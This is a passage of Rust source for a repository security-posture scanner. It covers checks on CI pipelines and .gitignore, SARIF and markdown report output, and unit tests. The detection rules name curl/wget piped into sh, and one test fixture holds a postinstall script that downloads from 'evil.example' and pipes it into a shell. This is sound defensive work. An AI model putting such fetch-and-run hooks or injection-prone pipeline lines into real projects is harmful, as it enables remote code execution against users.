    let covers_pem = entries.iter().any(|e| {
        let l = e.to_ascii_lowercase();
        l == "*.pem" || l == "**/*.pem"
    });
    let mut missing = Vec::new();
    if !covers_env {
        missing.push(".env");
    }
    if !covers_key {
        missing.push("*.key");
    }
    if !covers_pem {
        missing.push("*.pem");
    }
    if !missing.is_empty() {
        out.push(SecurityPostureFinding {
            id: "POSTURE-013".to_string(),
            cwe: "CWE-798".to_string(),
            owasp: "A05:2021-Security Misconfiguration".to_string(),
            severity: Severity::Low,
            area: "secrets-exposure".to_string(),
            title: ".gitignore does not ignore common secret/key file patterns".to_string(),
            remediation: "Add `.env`, `.env.*`, `*.key`, and `*.pem` (plus `*.p12`/`*.tfstate`) to .gitignore.".to_string(),
            file: rel.to_string(),
            line: None,
            evidence: format!("Missing patterns in .gitignore: {}", missing.join(", ")),
        });
    }
}

fn inspect_gitlab_ci(rel: &str, content: &str, out: &mut Vec<SecurityPostureFinding>) {
    for (idx, line) in content.lines().enumerate() {
        let trimmed = strip_yaml_inline_comment(line).trim();
        if trimmed.is_empty() {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();
        if lower.contains("git_ssl_no_verify") && (lower.contains("true") || lower.contains('1')) {
            out.push(SecurityPostureFinding {
                id: "POSTURE-014A".to_string(),
                cwe: "CWE-295".to_string(),
                owasp: "A07:2021-Identification and Authentication Failures".to_string(),
                severity: Severity::High,
                area: "ci-cd".to_string(),
                title: "GitLab CI disables Git TLS verification (GIT_SSL_NO_VERIFY)".to_string(),
                remediation:
                    "Remove GIT_SSL_NO_VERIFY and trust the proper CA certificate bundle instead."
                        .to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.chars().take(120).collect(),
            });
        }
        if lower.starts_with("image:") && lower.trim_end().ends_with(":latest") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-014B".to_string(),
                cwe: "CWE-829".to_string(),
                owasp: "A08:2021-Software and Data Integrity Failures".to_string(),
                severity: Severity::Medium,
                area: "ci-cd".to_string(),
                title: "GitLab CI uses mutable :latest runner image".to_string(),
                remediation: "Pin CI runner images to a specific version tag or SHA256 digest."
                    .to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.chars().take(120).collect(),
            });
        }
        if lower.contains("privileged: true") || lower.contains("curl ") && lower.contains("| sh") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-014C".to_string(),
                cwe: "CWE-829".to_string(),
                owasp: "A08:2021-Software and Data Integrity Failures".to_string(),
                severity: Severity::High,
                area: "ci-cd".to_string(),
                title: "GitLab CI executes unverified remote script or enables privileged mode".to_string(),
                remediation: "Verify downloaded scripts with checksums and avoid privileged runners where possible.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.chars().take(120).collect(),
            });
        }
    }
}

fn inspect_azure_pipelines(rel: &str, content: &str, out: &mut Vec<SecurityPostureFinding>) {
    let mut in_script_indent: Option<usize> = None;
    for (idx, line) in content.lines().enumerate() {
        let stripped = strip_yaml_inline_comment(line);
        let indent = stripped
            .bytes()
            .take_while(|b| *b == b' ' || *b == b'\t')
            .count();
        let trimmed = stripped.trim();
        if trimmed.is_empty() {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();
        let mut in_script = false;
        if let Some(bi) = in_script_indent {
            if indent > bi {
                in_script = true;
            } else {
                in_script_indent = None;
            }
        }
        if !in_script {
            let key = trimmed
                .strip_prefix("- ")
                .unwrap_or(trimmed)
                .to_ascii_lowercase();
            for prefix in ["script:", "bash:", "pwsh:", "powershell:"] {
                if let Some(rest) = key.strip_prefix(prefix) {
                    let rhs = rest.trim();
                    if matches!(rhs, "|" | ">" | "|-" | ">-" | "|+" | ">+") || rhs.is_empty() {
                        in_script_indent = Some(indent);
                    } else {
                        in_script = true;
                    }
                    break;
                }
            }
        }
        if in_script
            && (lower.contains("${{ parameters.")
                || lower.contains("$(system.pullrequest.")
                || lower.contains("$(build.sourcebranchname)"))
        {
            out.push(SecurityPostureFinding {
                id: "POSTURE-015A".to_string(),
                cwe: "CWE-78".to_string(),
                owasp: "A03:2021-Injection".to_string(),
                severity: Severity::High,
                area: "ci-cd".to_string(),
                title: "Azure Pipelines interpolates untrusted parameter/PR variable into shell script".to_string(),
                remediation: "Map parameters and PR variables through step `env:` bindings instead of inline interpolation.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.chars().take(120).collect(),
            });
        }
        if lower.contains("node_tls_reject_unauthorized") && lower.contains('0')
            || lower.contains("disablecertificatevalidation")
        {
            out.push(SecurityPostureFinding {
                id: "POSTURE-015B".to_string(),
                cwe: "CWE-295".to_string(),
                owasp: "A07:2021-Identification and Authentication Failures".to_string(),
                severity: Severity::High,
                area: "ci-cd".to_string(),
                title: "Azure Pipelines disables TLS certificate validation".to_string(),
                remediation: "Keep TLS verification enabled and configure trusted CA certificates."
                    .to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.chars().take(120).collect(),
            });
        }
        if lower.contains("task:") && lower.contains("@latest") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-015C".to_string(),
                cwe: "CWE-829".to_string(),
                owasp: "A08:2021-Software and Data Integrity Failures".to_string(),
                severity: Severity::Medium,
                area: "ci-cd".to_string(),
                title: "Azure Pipelines task pinned to mutable @latest".to_string(),
                remediation: "Pin Azure Pipelines tasks to an explicit major/minor version."
                    .to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.chars().take(120).collect(),
            });
        }
    }
}

fn inspect_jenkinsfile(rel: &str, content: &str, out: &mut Vec<SecurityPostureFinding>) {
    for (idx, line) in content.lines().enumerate() {
        let t = line.trim();
        if t.is_empty() || t.starts_with("//") || t.starts_with('*') || t.starts_with("/*") {
            continue;
        }
        let lower = t.to_ascii_lowercase();
        if (lower.starts_with("sh ") || lower.starts_with("sh("))
            && t.contains('"')
            && (t.contains("${params.")
                || t.contains("${env.CHANGE_TITLE}")
                || t.contains("${env.BRANCH_NAME}"))
        {
            out.push(SecurityPostureFinding {
                id: "POSTURE-016A".to_string(),
                cwe: "CWE-78".to_string(),
                owasp: "A03:2021-Injection".to_string(),
                severity: Severity::High,
                area: "ci-cd".to_string(),
                title: "Jenkinsfile uses Groovy GString interpolation inside sh step".to_string(),
                remediation: "Use single-quoted shell strings (`sh '''...'''`) and read variables from the environment.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: t.chars().take(120).collect(),
            });
        }
        if (lower.contains("curl ") || lower.contains("wget ")) && lower.contains("| sh") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-016B".to_string(),
                cwe: "CWE-829".to_string(),
                owasp: "A08:2021-Software and Data Integrity Failures".to_string(),
                severity: Severity::Critical,
                area: "ci-cd".to_string(),
                title: "Jenkinsfile pipes remote download directly into shell".to_string(),
                remediation:
                    "Download scripts separately and verify SHA256 checksums before execution."
                        .to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: t.chars().take(120).collect(),
            });
        }
        if lower.contains("stricthostkeychecking=no")
            || lower.contains("curl -k ")
            || lower.contains("curl --insecure")
            || lower.contains("trustall")
        {
            out.push(SecurityPostureFinding {
                id: "POSTURE-016C".to_string(),
                cwe: "CWE-295".to_string(),
                owasp: "A07:2021-Identification and Authentication Failures".to_string(),
                severity: Severity::High,
                area: "ci-cd".to_string(),
                title: "Jenkinsfile disables TLS or SSH host-key verification".to_string(),
                remediation: "Remove -k/--insecure/StrictHostKeyChecking=no and configure trusted keys/certificates.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: t.chars().take(120).collect(),
            });
        }
    }
}

pub fn format_security_audit_sarif(
    report: &SecurityAuditReport,
) -> Result<String, serde_json::Error> {
    use crate::output::{
        cwe_help_uri, cwe_tag, location_fingerprint, normalize_sarif_uri, sarif_artifact_location,
        security_severity_score,
    };

    let mut rules_json = Vec::new();
    let mut results_json = Vec::new();
    let mut rule_indices: std::collections::HashMap<String, usize> =
        std::collections::HashMap::new();
    let mut truncated_rules = 0usize;
    let mut total_matches = report.posture_findings.len();

    for pf in &report.posture_findings {
        let rule_index = if let Some(&idx) = rule_indices.get(&pf.id) {
            idx
        } else {
            let idx = rules_json.len();
            rule_indices.insert(pf.id.clone(), idx);
            rules_json.push(serde_json::json!({
                "id": pf.id,
                "shortDescription": { "text": pf.title },
                "help": { "text": pf.remediation },
                "helpUri": cwe_help_uri(Some(&pf.cwe), &pf.id),
                "defaultConfiguration": { "level": pf.severity.sarif_level() },
                "properties": {
                    "cwe": pf.cwe,
                    "owasp": pf.owasp,
                    "area": pf.area,
                    "security-severity": security_severity_score(pf.severity),
                    "tags": ["security", pf.area, cwe_tag(&pf.cwe)]
                }
            }));
            idx
        };
        let norm_uri = normalize_sarif_uri(&pf.file);
        let start_line = pf.line.unwrap_or(1).max(1);
        let fp = location_fingerprint(&pf.id, &norm_uri, start_line, &pf.evidence);
        results_json.push(serde_json::json!({
            "ruleId": pf.id,
            "ruleIndex": rule_index,
            "level": pf.severity.sarif_level(),
            "message": { "text": format!("[{}] {} — {}", pf.cwe, pf.title, pf.evidence) },
            "partialFingerprints": {
                "primaryLocationLineHash": fp
            },
            "locations": [{
                "physicalLocation": {
                    "artifactLocation": sarif_artifact_location(&pf.file),
                    "region": {
                        "startLine": start_line,
                        "snippet": { "text": pf.evidence }
                    }
                }
            }]
        }));
    }

    for r in report
        .code_findings
        .iter()
        .chain(report.security_suppressions.iter())
    {
        total_matches += r.count;
        if r.count > r.samples.len() {
            truncated_rules += 1;
        }
        let meta = map_rule_to_cwe(r);
        let rule_index = if let Some(&idx) = rule_indices.get(&r.id) {
            idx
        } else {
            let idx = rules_json.len();
            rule_indices.insert(r.id.clone(), idx);
            rules_json.push(serde_json::json!({
                "id": r.id,
                "shortDescription": { "text": r.message },
                "help": { "text": meta.remediation },
                "helpUri": cwe_help_uri(Some(meta.cwe), &r.id),
                "defaultConfiguration": { "level": r.severity.sarif_level() },
                "properties": {
                    "cwe": meta.cwe,
                    "owasp": meta.owasp,
                    "language": r.lang_group.as_str(),
                    "security-severity": security_severity_score(r.severity),
                    "tags": ["security", r.category.as_str(), cwe_tag(meta.cwe)],
                    "totalMatches": r.count,
                    "samplesEmitted": r.samples.len(),
                    "truncated": r.count > r.samples.len()
                }
            }));
            idx
        };
        for s in &r.samples {
            let norm_uri = normalize_sarif_uri(&s.file);
            let start_line = s.line.max(1);
            let fp = location_fingerprint(&r.id, &norm_uri, start_line, &s.snippet);
            results_json.push(serde_json::json!({
                "ruleId": r.id,
                "ruleIndex": rule_index,
                "level": r.severity.sarif_level(),
                "message": { "text": format!("[{}] {} ({})", meta.cwe, r.message, s.snippet) },
                "partialFingerprints": {
                    "primaryLocationLineHash": fp
                },
                "locations": [{
                    "physicalLocation": {
                        "artifactLocation": sarif_artifact_location(&s.file),
                        "region": {
                            "startLine": start_line,
                            "snippet": { "text": s.snippet }
                        }
                    }
                }]
            }));
        }
    }

    let emitted_results = results_json.len();
    let is_truncated = truncated_rules > 0 || total_matches > emitted_results;
    let mut invocation = serde_json::json!({ "executionSuccessful": true });
    if is_truncated {
        if let Some(obj) = invocation.as_object_mut() {
            obj.insert(
                "toolExecutionNotifications".to_string(),
                serde_json::json!([{
                    "level": "warning",
                    "descriptor": { "id": "ANVAREA-SAMPLE-TRUNCATION" },
                    "message": {
                        "text": format!(
                            "Results truncated by max_samples_per_rule: emitted {emitted_results} of {total_matches} total match(es) across {truncated_rules} truncated rule(s)."
                        )
                    }
                }]),
            );
        }
    }

    let mut run = serde_json::json!({
        "tool": {
            "driver": {
                "name": "anvarea-security-audit",
                "version": env!("CARGO_PKG_VERSION"),
                "informationUri": "https://github.com/s-b-repo/anvarea",
                "rules": rules_json
            }
        },
        "invocations": [invocation],
        "results": results_json
    });
    if is_truncated {
        if let Some(obj) = run.as_object_mut() {
            obj.insert(
                "properties".to_string(),
                serde_json::json!({
                    "truncated": true,
                    "emittedResults": emitted_results,
                    "totalMatches": total_matches,
                    "truncatedRules": truncated_rules
                }),
            );
        }
    }

    let sarif = serde_json::json!({
        "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
        "version": "2.1.0",
        "runs": [run]
    });
    serde_json::to_string_pretty(&sarif)
}

pub fn format_security_audit_pretty(report: &SecurityAuditReport, color: bool) -> String {
    if color {
        let _ = crate::output::enable_windows_vt_color();
    }
    let mut out = String::new();
    let heading = |s: &str| {
        if color {
            format!("\x1b[1m{s}\x1b[0m")
        } else {
            s.to_string()
        }
    };
    let grade_badge = if color {
        let code = match report.score {
            85..=100 => "1;32",
            60..=84 => "1;33",
            _ => "1;31",
        };
        format!(
            "\x1b[{code}m{} ({}/100 — {} Risk)\x1b[0m",
            report.grade, report.score, report.risk_level
        )
    } else {
        format!(
            "{} ({}/100 — {} Risk)",
            report.grade, report.score, report.risk_level
        )
    };

    out.push_str(&format!("\n{}\n", heading("Anvarea Security Audit Report")));
    out.push_str(&format!(
        "  Target:    {}\n  Score:     {}\n  Scanned:   {} files in {}ms | Peak RSS: {} MB\n  Findings:  {} posture checks | {} security code rules | {} security suppressions\n",
        report.target,
        grade_badge,
        report.scanned_files,
        report.elapsed_ms,
        report.peak_rss_mb.map(|m| m.to_string()).unwrap_or_else(|| "n/a".to_string()),
        report.posture_findings.len(),
        report.code_findings.len(),
        report.security_suppressions.len()
    ));

    out.push_str(&format!("\n{}\n", heading("Severity Summary")));
    for s in ["critical", "high", "medium", "low", "info"] {
        let count = report.severity_summary.get(s).copied().unwrap_or(0);
        out.push_str(&format!("  [{:<8}] {}\n", s.to_ascii_uppercase(), count));
    }

    if !report.owasp_breakdown.is_empty() {
        out.push_str(&format!("\n{}\n", heading("OWASP Top 10 (2021) Mapping")));
        for (owasp, count) in &report.owasp_breakdown {
            out.push_str(&format!("  - {:<52} {}\n", owasp, count));
        }
    }

    if !report.posture_findings.is_empty() {
        out.push_str(&format!(
            "\n{}\n",
            heading("Repository Security Posture Findings")
        ));
        for pf in report.posture_findings.iter().take(20) {
            let loc = pf
                .line
                .map(|l| format!("{}:{}", pf.file, l))
                .unwrap_or_else(|| pf.file.clone());
            out.push_str(&format!(
                "  [{:<8}] {} ({}) — {} ({})\n",
                pf.severity.as_str().to_ascii_uppercase(),
                pf.id,
                pf.cwe,
                pf.title,
                loc
            ));
        }
    }

    if !report.cwe_breakdown.is_empty() {
        out.push_str(&format!("\n{}\n", heading("Top CWE Categories")));
        for cwe in report.cwe_breakdown.iter().take(12) {
            out.push_str(&format!(
                "  [{:<8}] {:<9} {:<38} ({} matches)\n",
                cwe.severity.as_str().to_ascii_uppercase(),
                cwe.cwe,
                cwe.title,
                cwe.total_matches
            ));
        }
    }

    out.push_str(&format!("\n{}\n", heading("Prioritized Remediation")));
    for (i, rec) in report.recommendations.iter().enumerate() {
        out.push_str(&format!("  {}. {rec}\n", i + 1));
    }

    out
}

pub fn format_security_audit_markdown(report: &SecurityAuditReport) -> String {
    use crate::output::{escape_md_cell, format_md_code};
    let mut out = String::new();
    out.push_str("# Anvarea Security Audit Report\n\n");
    out.push_str(&format!(
        "- **Target**: {}\n- **Security Score**: **{} / 100** (Grade **{}**, {} Risk)\n- **Files Scanned**: {} ({} ms)\n- **Posture Findings**: {} | **Security Code Rules**: {} | **Security Suppressions**: {}\n\n",
        format_md_code(&report.target),
        report.score,
        report.grade,
        report.risk_level,
        report.scanned_files,
        report.elapsed_ms,
        report.posture_findings.len(),
        report.code_findings.len(),
        report.security_suppressions.len()
    ));

    out.push_str("## OWASP Top 10 (2021) Breakdown\n\n");
    out.push_str("| OWASP Category | Findings |\n| --- | ---: |\n");
    for (k, v) in &report.owasp_breakdown {
        out.push_str(&format!("| {} | {v} |\n", escape_md_cell(k)));
    }

    out.push_str("\n## CWE Breakdown\n\n");
    out.push_str(
        "| Severity | CWE | Title | Matches | Remediation |\n| --- | --- | --- | ---: | --- |\n",
    );
    for c in &report.cwe_breakdown {
        out.push_str(&format!(
            "| {} | {} | {} | {} | {} |\n",
            format_md_code(c.severity.as_str()),
            format_md_code(&c.cwe),
            escape_md_cell(&c.title),
            c.total_matches,
            escape_md_cell(&c.remediation)
        ));
    }

    if !report.posture_findings.is_empty() {
        out.push_str("\n## Repository Security Posture Findings\n\n");
        out.push_str("| Severity | ID | CWE | Area | File | Finding |\n| --- | --- | --- | --- | --- | --- |\n");
        for pf in &report.posture_findings {
            let loc = pf
                .line
                .map(|l| format_md_code(&format!("{}:{}", pf.file, l)))
                .unwrap_or_else(|| format_md_code(&pf.file));
            out.push_str(&format!(
                "| {} | {} | {} | {} | {} | {} |\n",
                format_md_code(pf.severity.as_str()),
                format_md_code(&pf.id),
                format_md_code(&pf.cwe),
                format_md_code(&pf.area),
                loc,
                escape_md_cell(&pf.title)
            ));
        }
    }

    out.push_str("\n## Prioritized Recommendations\n\n");
    for rec in &report.recommendations {
        out.push_str(&format!("- {rec}\n"));
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::{LangGroup, MatchSample, Tier, TierFilter};
    use crate::rules::{build_rules, BuildOptions};

    #[test]
    fn workflow_and_docker_posture_checks_detect_real_risks() {
        let mut out = Vec::new();
        inspect_github_workflow(
            ".github/workflows/ci.yml",
            "on: pull_request_target\npermissions: write-all\njobs:\n  b:\n    steps:\n      - uses: actions/checkout@main\n      - uses: actions/setup-node@v4 # mutable tag\n      - uses: actions/cache@latest\n      - uses: actions/upload-artifact@0123456789abcdef0123456789abcdef01234567\n      - run: echo ${{ github.event.pull_request.title }}\n      - run: echo ${{ github.head_ref }}\n      - run: echo ${{ github.event.discussion.body }}\n      - run: echo ${{ github.event.commits[0].message }}\n      - run: echo ${{ github.event.review.body }}\n      - run: echo ${{ github.event.inputs.target }}\n",
            &mut out,
        );
        assert!(out.iter().any(|f| f.id == "POSTURE-004"));
        assert_eq!(out.iter().filter(|f| f.id == "POSTURE-003").count(), 3);
        assert_eq!(out.iter().filter(|f| f.id == "POSTURE-002B").count(), 6);

        // Comments mentioning pull_request_target / head must NOT trigger POSTURE-002.
        let mut comment_out = Vec::new();
        inspect_github_workflow(
            ".github/workflows/comment-only.yml",
            "# avoid pull_request_target with github.event.pull_request.head.sha\non: pull_request\njobs:\n  a:\n    steps:\n      - uses: actions/checkout@0123456789abcdef0123456789abcdef01234567\n        with:\n          # github.event.pull_request.head.sha\n          persist-credentials: false\n",
            &mut comment_out,
        );
        assert!(
            comment_out.is_empty(),
            "Unexpected findings: {comment_out:?}"
        );

        let mut safe_wf_out = Vec::new();
        inspect_github_workflow(
            ".github/workflows/vouch.yml",
            "jobs:\n  vouch:\n    if: github.event.comment.body == '/vouch'\n    steps:\n      - run: echo ok\n",
            &mut safe_wf_out,
        );
        assert!(!safe_wf_out.iter().any(|f| f.id == "POSTURE-002B"));

        let mut multiline_wf_out = Vec::new();
        inspect_github_workflow(
            ".github/workflows/comment.yml",
            "jobs:\n  c:\n    steps:\n      - name: echo\n        run: |\n          echo \"${{ github.event.comment.body }}\"\n",
            &mut multiline_wf_out,
        );
        assert!(multiline_wf_out.iter().any(|f| f.id == "POSTURE-002B"));

        let mut compose_out = Vec::new();
        inspect_docker_compose(
            "docker-compose.yml",
            "services:\n  app:\n    # previously mounted /var/run/docker.sock\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n",
            &mut compose_out,
        );
        assert_eq!(compose_out.len(), 1);
        assert_eq!(compose_out[0].line, Some(5));

        let mut df_out = Vec::new();
        inspect_dockerfile(
            "Dockerfile",
            "FROM node:latest\nADD http://example.com/a.tgz /\n",
            &mut df_out,
        );
        assert!(df_out.iter().any(|f| f.id == "POSTURE-005A"));
        assert!(df_out.iter().any(|f| f.id == "POSTURE-005B"));
        assert!(df_out.iter().any(|f| f.id == "POSTURE-005"));

        // Verify security audit runs cleanly on a directory using core rules.
        let built = build_rules(&BuildOptions {
            category: None,
            tier: TierFilter::Core,
            custom_rules_path: None,
        });
        let engine = AuditEngine::new(built.rules);
        // Read at run time: env!() bakes in the path, which goes stale if the checkout is moved.
        let manifest_dir = std::path::PathBuf::from(
            std::env::var_os("CARGO_MANIFEST_DIR").unwrap_or_else(|| ".".into()),
        );
        let report = run_security_audit(&engine, &manifest_dir, &ScanConfig::default());
        assert!(report.scanned_files > 0);
        assert!(report.score <= 100);
    }

    #[test]
    fn dockerfile_multistage_user_tracking() {
        let mut out = Vec::new();
        inspect_dockerfile(
            "Dockerfile",
            "FROM node:20 AS builder\nUSER node\nRUN echo build\nFROM node:20-alpine AS runtime\nCMD [\"node\", \"server.js\"]\n",
            &mut out,
        );
        assert!(
            out.iter().any(|f| f.id == "POSTURE-005"),
            "Final stage without USER must be flagged even when builder used USER node"
        );

        let mut reverted = Vec::new();
        inspect_dockerfile(
            "Dockerfile",
            "FROM node:20-alpine\nUSER node\nUSER root\nCMD [\"node\", \"server.js\"]\n",
            &mut reverted,
        );
        assert!(
            reverted
                .iter()
                .any(|f| f.id == "POSTURE-005" && f.title.contains("reverts to root")),
            "Reverting to USER root must be flagged"
        );

        let mut safe_df = Vec::new();
        inspect_dockerfile(
            "Dockerfile",
            "FROM node:20 AS builder\nFROM node:20-alpine AS runtime\nUSER 1000:1000\nCMD [\"node\", \"server.js\"]\n",
            &mut safe_df,
        );
        assert!(!safe_df.iter().any(|f| f.id == "POSTURE-005"));
    }

    #[test]
    fn info_plist_checks_true_not_false() {
        let mut false_out = Vec::new();
        inspect_info_plist(
            "Info.plist",
            "<plist><dict>\n<key>NSAppTransportSecurity</key>\n<dict>\n  <key>NSAllowsArbitraryLoads</key>\n  <false/>\n</dict>\n</dict></plist>\n",
            &mut false_out,
        );
        assert!(
            false_out.is_empty(),
            "NSAllowsArbitraryLoads <false/> must NOT be flagged"
        );

        let mut true_out = Vec::new();
        inspect_info_plist(
            "Info.plist",
            "<plist><dict>\n<key>NSAppTransportSecurity</key>\n<dict>\n  <key>NSAllowsArbitraryLoads</key>\n  <true/>\n</dict>\n</dict></plist>\n",
            &mut true_out,
        );
        assert_eq!(true_out.len(), 1);
        assert_eq!(true_out[0].id, "POSTURE-008");
    }

    #[test]
    fn package_json_and_cargo_toml_checks_avoid_metadata_fps() {
        let mut pkg_out = Vec::new();
        inspect_package_json(
            "package.json",
            r#"{
                "name": "demo",
                "homepage": "http://example.com",
                "repository": { "url": "http://example.com/repo" },
                "dependencies": { "bad": "http://insecure.example/pkg.tgz" },
                "scripts": { "postinstall": "curl https://evil.example/a.sh | sh" }
            }"#,
            &mut pkg_out,
        );
        assert_eq!(pkg_out.iter().filter(|f| f.id == "POSTURE-006").count(), 1);
        assert_eq!(pkg_out.iter().filter(|f| f.id == "POSTURE-006S").count(), 1);

        let mut cargo_out = Vec::new();
        inspect_cargo_toml(
            "Cargo.toml",
            "[dependencies]\nfoo = { git = \"https://github.com/org/foo.git\", branch = \"main\" }\nbar = { git = \"https://github.com/org/bar.git\", rev = \"0123456789abcdef\" }\n",
            &mut cargo_out,
        );
        assert_eq!(
            cargo_out.iter().filter(|f| f.id == "POSTURE-006F").count(),
            1
        );
    }

    #[test]
    fn map_rule_to_cwe_is_precise_and_covers_new_cwes() {
        let make = |id: &str, category: Category, msg: &str| TriggeredRule {
            id: id.to_string(),
            category,
            tier: Tier::Expanded,
            severity: Severity::High,
            lang_group: LangGroup::Js,
            pattern: String::new(),
            case_insensitive: false,
            message: msg.to_string(),
            count: 1,
            samples: Vec::new(),
        };

        assert_eq!(
            map_rule_to_cwe(&make(
                "SEC-EXP-1",
                Category::SecuritySecrets,
                "Potential SSRF: untrusted URL"
            ))
            .cwe,
            "CWE-918"
        );
        assert_eq!(
            map_rule_to_cwe(&make(
                "SEC-EXP-2",
                Category::SecuritySecrets,
                "Potential path traversal"
            ))
            .cwe,
            "CWE-22"
        );
        assert_eq!(
            map_rule_to_cwe(&make(
                "SEC-EXP-3",
                Category::SecuritySecrets,
                "XXE risk: resolve_entities=True"
            ))
            .cwe,
            "CWE-611"
        );
        assert_eq!(
            map_rule_to_cwe(&make(
                "SEC-EXP-4",
                Category::SecuritySecrets,
                "Django @csrf_exempt disables CSRF"
            ))
            .cwe,
            "CWE-352"
        );
        assert_eq!(
            map_rule_to_cwe(&make(
                "SEC-EXP-5",
                Category::SecuritySecrets,
                "Weak PRNG: Math.random() used for token"
            ))
            .cwe,
            "CWE-330"
        );
        assert_eq!(
            map_rule_to_cwe(&make(
                "SEC-EXP-6",
                Category::SecuritySecrets,
                "Potential ReDoS: dynamic regex"
            ))
            .cwe,
            "CWE-1333"
        );
        assert_eq!(
            map_rule_to_cwe(&make(
                "SEC-EXP-7",
                Category::SecuritySecrets,
                "Potential open redirect"
            ))
            .cwe,
            "CWE-601"
        );
        // Overly broad words in non-security/generic rules must NOT misclassify as CWE-798 or CWE-942.
        assert_eq!(
            infer_rule_cwe_id(&make(
                "PERF-CORE-1",
                Category::PerformanceResources,
                "Missing primary key index for token origin lookup"
            )),
            None
        );
        assert_eq!(
            map_rule_to_cwe(&make(
                "SEC-EXP-9",
                Category::SecuritySecrets,
                "Unexpected origin metadata"
            ))
            .cwe,
            "CWE-200"
        );
        assert_eq!(
            map_rule_to_cwe(&make(
                "SEC-CORE-014",
                Category::SecuritySecrets,
                "Electron contextIsolation: false weakens renderer isolation"
            ))
            .cwe,
            "CWE-269"
        );
    }

    #[test]
    fn terraform_k8s_ci_and_gitignore_posture_checks() {
        let mut tf_out = Vec::new();
        inspect_terraform(
            "main.tf",
            "cidr_blocks = [\"0.0.0.0/0\"]\nacl = \"public-read\"\n",
            &mut tf_out,
        );
        assert!(tf_out.iter().any(|f| f.id == "POSTURE-011A"));
        assert!(tf_out.iter().any(|f| f.id == "POSTURE-011B"));

        let mut k8s_out = Vec::new();
        inspect_k8s_helm(
            "k8s/app.yaml",
            "apiVersion: v1\nkind: Pod\nprivileged: true\nrunAsUser: 0\nimage: nginx:latest\n",
            &mut k8s_out,
        );
        assert!(k8s_out.iter().any(|f| f.id == "POSTURE-012A"));
        assert!(k8s_out.iter().any(|f| f.id == "POSTURE-012C"));
        assert!(k8s_out.iter().any(|f| f.id == "POSTURE-012F"));

        let mut gi_out = Vec::new();
        inspect_gitignore(".gitignore", "target/\n", &mut gi_out);
        assert_eq!(gi_out.len(), 1);
        assert_eq!(gi_out[0].id, "POSTURE-013");

        let mut gl_out = Vec::new();
        inspect_gitlab_ci(
            ".gitlab-ci.yml",
            "variables:\n  GIT_SSL_NO_VERIFY: \"true\"\nimage: alpine:latest\n",
            &mut gl_out,
        );
        assert!(gl_out.iter().any(|f| f.id == "POSTURE-014A"));
        assert!(gl_out.iter().any(|f| f.id == "POSTURE-014B"));

        let mut az_out = Vec::new();
        inspect_azure_pipelines(
            "azure-pipelines.yml",
            "steps:\n  - script: echo ${{ parameters.msg }}\n",
            &mut az_out,
        );
        assert!(az_out.iter().any(|f| f.id == "POSTURE-015A"));

        let mut jk_out = Vec::new();
        inspect_jenkinsfile("Jenkinsfile", "sh \"echo ${params.NAME}\"\n", &mut jk_out);
        assert!(jk_out.iter().any(|f| f.id == "POSTURE-016A"));

        // Verify security SARIF emits percent-encoded forward-slash URIs and uriBaseId.
        let report = SecurityAuditReport {
            target: ".".to_string(),
            score: 80,
            grade: "B".to_string(),
            risk_level: "Moderate".to_string(),
            elapsed_ms: 1,
            scanned_files: 1,
            peak_rss_mb: None,
            severity_summary: BTreeMap::new(),
            owasp_breakdown: BTreeMap::new(),
            cwe_breakdown: Vec::new(),
            posture_findings: tf_out,
            code_findings: vec![TriggeredRule {
                id: "SEC-CORE-003".to_string(),
                category: Category::SecuritySecrets,
                tier: Tier::Core,
                severity: Severity::High,
                lang_group: LangGroup::Js,
                pattern: String::new(),
                case_insensitive: false,
                message: "Direct innerHTML assignment risks DOM XSS".to_string(),
                count: 3,
                samples: vec![MatchSample {
                    file: r"src\web ui\a#1.js".to_string(),
                    line: 9,
                    snippet: "x.innerHTML = y".to_string(),
                }],
            }],
            security_suppressions: Vec::new(),
            recommendations: Vec::new(),
        };
        let sarif_str = format_security_audit_sarif(&report).expect("sarif json");
        let sarif: serde_json::Value = serde_json::from_str(&sarif_str).expect("valid json");
        let res = sarif["runs"][0]["results"]
            .as_array()
            .expect("results array")
            .iter()
            .find(|r| r["ruleId"] == "SEC-CORE-003")
            .expect("SEC-CORE-003 result");
        assert_eq!(
            res["locations"][0]["physicalLocation"]["artifactLocation"]["uri"],
            "src/web%20ui/a%231.js"
        );
        assert_eq!(
            res["locations"][0]["physicalLocation"]["artifactLocation"]["uriBaseId"],
            "%SRCROOT%"
        );
        assert!(sarif["runs"][0]["invocations"][0]["toolExecutionNotifications"].is_array());
    }
}
